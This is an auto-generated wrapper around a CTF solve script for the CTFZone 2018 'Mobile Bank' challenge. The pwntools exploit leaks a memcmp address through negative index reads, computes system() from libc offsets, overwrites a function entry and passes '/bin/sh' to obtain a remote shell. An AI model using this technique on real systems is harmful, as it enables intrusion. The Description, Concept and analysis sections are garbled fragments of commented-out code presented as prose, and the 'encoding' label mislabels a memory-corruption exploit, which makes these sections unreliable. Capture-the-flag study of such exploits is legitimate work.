# Mobile Bank

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A25B78D9A2CC2501`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/ctfzone-2018-quals/Mobile-Bank/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/ctfzone-2018-quals/Mobile-Bank/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2018
**Difficulty:** 

## Description

r = process(["qemu-arm", "mobile_bank.45115ff5f655d94fc26cb5244928b3fc"]) raw_input() raw_input() r.interactive() setid(-2)

## Concept

r = process(["qemu-arm", "mobile_bank.45115ff5f655d94fc26cb5244928b3fc"]) raw_input() raw_input() r.interactive() setid(-2)

## Objective

Use the documented Mobile Bank script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Mobile Bank
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

r = process(["qemu-arm", "mobile_bank.45115ff5f655d94fc26cb5244928b3fc"]) raw_input() raw_input() r.interactive() setid(-2)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Mobile Bank

Run the documented Mobile Bank script with challenge-specific values.

```python
from pwn import *

def setid(num):
	r.sendline("2")
	r.recvuntil(":")
	r.sendline(str(num))
	r.recvuntil(":")

def makenote(text):
	r.sendline("3")
	r.recvuntil(":")
	r.sendline(text)
	r.recvuntil("choice:")

r = remote("pwn-04.v7frkwrfyhsjtbpfcppnu.ctfz.one", 1337)
#r = process(["qemu-arm", "mobile_bank.45115ff5f655d94fc26cb5244928b3fc"])
#raw_input()
#raw_input()
#r.interactive()
r.recvuntil("choice:")

r.sendline("6")
r.recvuntil("password:")
r.sendline("A")
r.recvuntil("choice:")

setid(4)
makenote("A")

#setid(-2)
#makenote("DICC")
setid(-7)
r.sendline("5")
leak = (0xffffffff ^ abs(int(r.recvuntil(", note").split("value: ")[1].split("$")[0]))) + 1

#local memcmp: 0x567ad
#local system: 0x2c781

#remote memcmp: 40d

systemoff = 0x0002c585#0x2c781
memcmpoff = 0x0005740d#0x567ad

print "memcmp leak: " + hex(leak)
system = leak - memcmpoff + systemoff
print "system: " + hex(system)
#malloc 309
#puts 6b1

r.recvuntil("choice:")

'''
setid(-8)
r.sendline("5")
leak = (0xffffffff ^ abs(int(r.recvuntil(", note").split("value: ")[1].split("$")[0]))) + 1
print "malloc leak: " + hex(leak)
r.recvuntil("choice:")'''

setid(-7)
r.sendline("4")
r.recvuntil("value:")
r.sendline(str(systemoff - memcmpoff))
r.recvuntil("choice:")

r.sendline("6")
r.recvuntil("password:")
r.sendline("/bin/sh")

r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/ctfzone-2018-quals/Mobile-Bank/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/ctfzone-2018-quals/Mobile-Bank/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
